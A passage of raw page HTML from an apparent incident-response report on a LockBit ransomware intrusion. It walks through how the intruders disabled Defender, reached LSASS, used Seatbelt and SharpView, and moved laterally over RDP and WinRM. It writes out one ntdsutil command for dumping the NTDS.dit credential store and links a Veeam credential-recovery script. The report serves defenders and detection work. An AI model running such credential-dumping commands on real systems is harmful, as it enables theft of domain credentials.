href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_007.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41669" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_007.png" alt="" width="842" height="628" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_007.png 842w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_007-300x224.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_007-768x573.png 768w" sizes="auto, (max-width: 842px) 100vw, 842px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">As part of their defense evasion strategy, the threat actor employed several methods to disable Windows Defender. While on a file server, the threat actor edited the group policy setting related to Windows Defender. Threat actor opening group policy:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_007-2.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41678" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_007-2.png" alt="" width="704" height="501" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_007-2.png 704w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_007-2-300x213.png 300w" sizes="auto, (max-width: 704px) 100vw, 704px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Section of interest to threat actor:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_008.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41668" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_008.png" alt="" width="568" height="246" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_008.png 568w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_008-300x130.png 300w" sizes="auto, (max-width: 568px) 100vw, 568px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Registry modification observed minutes later on the host:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_009.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41667" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_009.png" alt="" width="699" height="225" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_009.png 699w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_009-300x97.png 300w" sizes="auto, (max-width: 699px) 100vw, 699px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The command shown below utilizes WMIC to remotely create a process on a backup server. This process then executes a PowerShell script designed to disable real-time monitoring in Windows Defender.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_010.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41666" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_010.png" alt="" width="2680" height="354" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_010.png 2680w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_010-300x40.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_010-1024x135.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_010-768x101.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_010-1536x203.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_010-2048x271.png 2048w" sizes="auto, (max-width: 2680px) 100vw, 2680px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Process injection into various legitimate processes on several systems was observed using the CreateRemoteThread API call. This occurred with both the initial access file and later with various PowerShell Cobalt Strike beacons.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_011.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41665" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_011.png" alt="" width="522" height="308" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_011.png 522w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_011-300x177.png 300w" sizes="auto, (max-width: 522px) 100vw, 522px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_012.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41664" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_012.png" alt="" width="2550" height="891" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_012.png 2550w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_012-300x105.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_012-1024x358.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_012-768x268.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_012-1536x537.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_012-2048x716.png 2048w" sizes="auto, (max-width: 2550px) 100vw, 2550px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><h2 id="credential-access" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#credential-access" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Credential Access</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">During the credential access phase, the threat actor leveraged the injected process WUAUCLT to access the LSASS memory space on the beachhead, a file server, and a backup server. The access permissions granted were 0x1010 and 0x1fffff, both of which are indicative of credential theft activities.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41721" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1.png" alt="" width="3216" height="359" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1.png 3216w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1-300x33.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1-1024x114.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1-768x86.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1-1536x171.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_013-1-2048x229.png 2048w" sizes="auto, (max-width: 3216px) 100vw, 3216px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"> </p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The code 0x1010 is broken down as follows:</p><ul class="wp-block-list" style="box-sizing: border-box; margin: 0px 0px 1.75em 1.3125em; padding: 0px 0px 0px 20px; list-style: disc;"><li style="box-sizing: inherit;"><strong style="box-sizing: inherit; font-weight: bold;">0x00000010 (VMRead):</strong><span> </span>Grants the ability to read memory from a process.</li><li style="box-sizing: inherit;"><strong style="box-sizing: inherit; font-weight: bold;">0x00001000 (QueryLimitedInfo):</strong><span> </span>Allows retrieval of certain process-related information.</li></ul><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">In contrast, the code 0x1fffff provides full access rights to a process, making it a clear indicator of credential-stealing tools. A suspicious CallTrace marked with UNKNOWN also revealed injected code activity.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Additionally, the threat actor attempted to use NTDSUtil via PowerShell remoting to extract credentials. However, this attempt was prevented by Windows Defender.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Attempted NTDS.dit dump:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">C: \Windows\System32\ntdsutil.exe ac in ntds ifm cr fu C:\users \public\music\1
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Windows Defender event logs indicate that an attempt to dump credentials was blocked:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_014.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41662" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_014.png" alt="" width="1973" height="262" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_014.png 1973w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_014-300x40.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_014-1024x136.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_014-768x102.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_014-1536x204.png 1536w" sizes="auto, (max-width: 1973px) 100vw, 1973px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">On a backup server, the threat actor executed a PowerShell script named Veeam-Get-Creds.ps1. This script is publicly<span> </span><a href="https://github.com/sadshade/veeam-creds/blob/main/Veeam-Get-Creds.ps1" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">available on GitHub</a><span> </span>as a method of recovering passwords from the Veeam Backup and Replication credential manager.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_015.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41661" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_015.png" alt="" width="445" height="115" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_015.png 445w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_015-300x78.png 300w" sizes="auto, (max-width: 445px) 100vw, 445px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><figure class="wp-block-image" style="margin: 0px; box-sizing: inherit; display: block;"></figure><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_016.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41660" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_016.png" alt="" width="698" height="773" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_016.png 698w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_016-271x300.png 271w" sizes="auto, (max-width: 698px) 100vw, 698px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Additionally, while on a file server, the threat actor was able to locate a file pertaining to shared account(s):</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_017-1.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41723" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_017-1.png" alt="" width="1031" height="54" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_017-1.png 1031w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_017-1-300x16.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_017-1-1024x54.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_017-1-768x40.png 768w" sizes="auto, (max-width: 1031px) 100vw, 1031px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"> </p><h2 id="discovery" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#discovery" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Discovery</a></h2><h4 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 20px;">setup_wm.exe</h4><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Around an hour after the initial access occurred a single PowerShell command was observed from the Cobalt Stike beacon running the well known nltest Microsoft utility to discover Active Directory domain controllers.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_018.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41658" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_018.png" alt="" width="1891" height="200" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_018.png 1891w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_018-300x32.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_018-1024x108.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_018-768x81.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_018-1536x162.png 1536w" sizes="auto, (max-width: 1891px) 100vw, 1891px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Right after this, the threat actor immediately pivoted to the domain controller. But after gaining lateral access to that host, they returned to the beachhead for more discovery actions.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_019.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41657" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_019.png" alt="" width="1976" height="407" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_019.png 1976w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_019-300x62.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_019-1024x211.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_019-768x158.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_019-1536x316.png 1536w" sizes="auto, (max-width: 1976px) 100vw, 1976px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Around this same time on the beachhead an injected process, WUAUCLT.exe, was also observed loading Seatbelt and SharpView modules.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_020.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41656" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_020.png" alt="" width="2964" height="970" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_020.png 2964w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_020-300x98.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_020-1024x335.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_020-768x251.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_020-1536x503.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_020-2048x670.png 2048w" sizes="auto, (max-width: 2964px) 100vw, 2964px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><ul class="wp-block-list" style="box-sizing: border-box; margin: 0px 0px 1.75em 1.3125em; padding: 0px 0px 0px 20px; list-style: disc;"><li style="box-sizing: inherit;"><a href="https://github.com/GhostPack/Seatbelt" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Seatbelt<span> </span></a>is a post-exploitation tool designed to gather recon about a system. It can collect data like security settings, credentials, browser history, and more.</li><li style="box-sizing: inherit;"><a href="https://github.com/tevora-threat/SharpView/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">SharpView<span> </span></a>is an AD recon tool that can map an entire AD environment and provide key details like users, groups, permissions, and relationships.</li></ul><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">During the first day, the threat actor dropped a binary check.exe onto a file server.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_021.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41655" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_021.png" alt="" width="691" height="502" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_021.png 691w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_021-300x218.png 300w" sizes="auto, (max-width: 691px) 100vw, 691px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">This Visual Basic GUI software accepts an IP address as input and generates multiple files with detailed information about the corresponding computer.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_022.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41654" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_022.png" alt="" width="1208" height="1300" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_022.png 1208w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_022-279x300.png 279w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_022-952x1024.png 952w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_022-768x826.png 768w" sizes="auto, (max-width: 1208px) 100vw, 1208px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Around the same time as the threat actor was running check.exe, they initiated a remote PowerShell session to a domain controller to run some Active Directory discovery using PowerShell.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_023.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41653" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_023.png" alt="" width="712" height="134" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_023.png 712w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_023-300x56.png 300w" sizes="auto, (max-width: 712px) 100vw, 712px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">On a file server the threat actor reviewed Windows Task Manager several times.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_024.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41652" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_024.png" alt="" width="1895" height="271" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_024.png 1895w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_024-300x43.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_024-1024x146.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_024-768x110.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_024-1536x220.png 1536w" sizes="auto, (max-width: 1895px) 100vw, 1895px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Throughout the intrusion the threat actor reviewed Group Policy settings. On the first day, they checked Windows Defender settings on a file server. On the final day, they checked on the backup server after completing their ransom deployment.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_025.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41651" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_025.png" alt="" width="1927" height="220" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_025.png 1927w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_025-300x34.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_025-1024x117.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_025-768x88.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_025-1536x175.png 1536w" sizes="auto, (max-width: 1927px) 100vw, 1927px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><h2 id="lateral-movement" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#lateral-movement" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Lateral Movement</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">RDP</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_026.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41650" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_026.png" alt="" width="1300" height="1246" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_026.png 1300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_026-300x288.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_026-1024x981.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_026-768x736.png 768w" sizes="auto, (max-width: 1300px) 100vw, 1300px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor was observed using RDP during the intrusion. In the first two days, they leveraged a file server as a pivot host. On the final day, RDP sessions were initiated from the beachhead host to both a file server and a backup server.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_027.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41649" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_027.png" alt="" width="2068" height="159" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_027.png 2068w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_027-300x23.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_027-1024x79.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_027-768x59.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_027-1536x118.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_027-2048x157.png 2048w" sizes="auto, (max-width: 2068px) 100vw, 2068px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Authentication data from normal 4624 events was absent from the data collected, but using Microsoft-Windows-TerminalServices-LocalSessionManager eventID 21 logs, we were able to identify the logon activity.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_028.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41648" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_028.png" alt="" width="452" height="109" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_028.png 452w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_028-300x72.png 300w" sizes="auto, (max-width: 452px) 100vw, 452px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">WinRM</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">During the first day, the threat actor started a remote PowerShell session from the file server to a domain controller using WinRM. This session was then used to run Active Directory discovery commands. This was logged in Windows PowerShell logs eventID’s<tcxspan tcxhref="41034104" title="Call  4103/4104. via 3CX" style="box-sizing: inherit; text-decoration: underline; cursor: pointer;"><span> </span>4103/4104.</tcxspan></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Local Host:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_029.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41647" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_029.png" alt="" width="458" height="114" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_029.png 458w, 